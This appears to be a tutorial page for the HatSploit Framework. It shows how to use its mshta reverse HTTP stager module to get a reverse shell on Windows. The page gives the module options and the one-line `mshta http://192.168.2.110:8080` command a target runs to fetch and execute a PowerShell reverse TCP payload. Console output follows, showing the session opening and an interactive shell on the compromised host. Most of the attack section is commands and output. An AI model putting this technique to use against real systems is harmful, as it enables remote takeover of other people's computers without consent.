HatSploit Framework one has the ability to exploit Windows through one-line command entered in the command prompt (`cmd.exe`). This is a very simple method to obtain reverse shell with Windows machine, HatSploit starts http server and hosts `*.hta` file on it, after this, all we need from a target is to run `mshta http://<server>`. After this, HatSploit will send the payload we specified in the module to the target (learn about payloads here - [[HatSploit Payloads]]).

## Practising

So, let's use `exploit/windows/stager/mshta_reverse_http` module to start server and host our `*.hta` file. Run the `show options` command to see all possible options to fill in.

```
(hsf)> use exploit/windows/stager/mshta_reverse_http
[*] Using default payload windows/generic/powershell_reverse_tcp...
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)> show options
 
Module Options (exploit/windows/stager/mshta_reverse_http):
 
    Option     Value                                     Required    Description                      
    ------     -----                                     --------    -----------                      
    FOREVER    no                                        no          Start listener forever.          
    PAYLOAD    windows/generic/powershell_reverse_tcp    yes         Payload to use.                  
    SHOST      192.168.2.110                             yes         Host to start http server on.    
    SPORT      8080                                      yes         Port to start http server on.    
    SRVHOST    0.0.0.0                                   yes         Local host to listen on.         
    SRVPORT    8888                                      yes         Local port to listen on.         
 
 
Payload Options (windows/generic/powershell_reverse_tcp):
 
    Option    Value            Required    Description    
    ------    -----            --------    -----------    
    LHOST     192.168.2.110    yes         Local host.    
    LPORT     8888             yes         Local port.

(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)>
```

Lucky, as you can see, we use `windows/generic/powershell_reverse_tcp` pre-configured by the module payload. This payload will be sent by the module to establish a PowerShell reverse tcp shell with our HatSploit, and we'll get the session opened.

Now we should just execute the `run` command to start our http server and wait for connections. For our module config, `mshta` command will look like this - `mshta http://192.168.2.110:8080`

After this command executed, we will get the session.

```
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)> run
[*] Configuring windows/generic/powershell_reverse_tcp payload...
[*] Generating payload...
[*] Starting http server on port 8080...
[*] Serving payload on http server...
[*] Listening for connections...
[*] Listening on port 8888...
[+] Connection from 192.168.2.114!
[*] Sending payload stage...
[+] Payload sent successfully!
[*] Connecting to 192.168.2.114...
[*] Establishing connection...
[*] Listening on port 8888...
[*] Connecting to 192.168.2.114...
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)>
```

Let's check that this works correctly. I'll spawn an interactive connection with the session we obtained after the payload executed.

```
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)> sessions -l
 
Opened Sessions (windows):
 
    ID    Type     Host             Port    
    --    ----     ----             ----    
    0     shell    192.168.2.114    8888    
 
(hsf: exploit: Windows mshta.exe Reverse HTTP Stager)> sessions -i windows 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

Microsoft Windows [Version 6.1.7601]
(c) Microsoft Corporation (Microsoft Corp.), 2009. All rights reserved.

C:\Users\FELIX>whoami
whoami
felix-pb\felix

C:\Users\FELIX>
```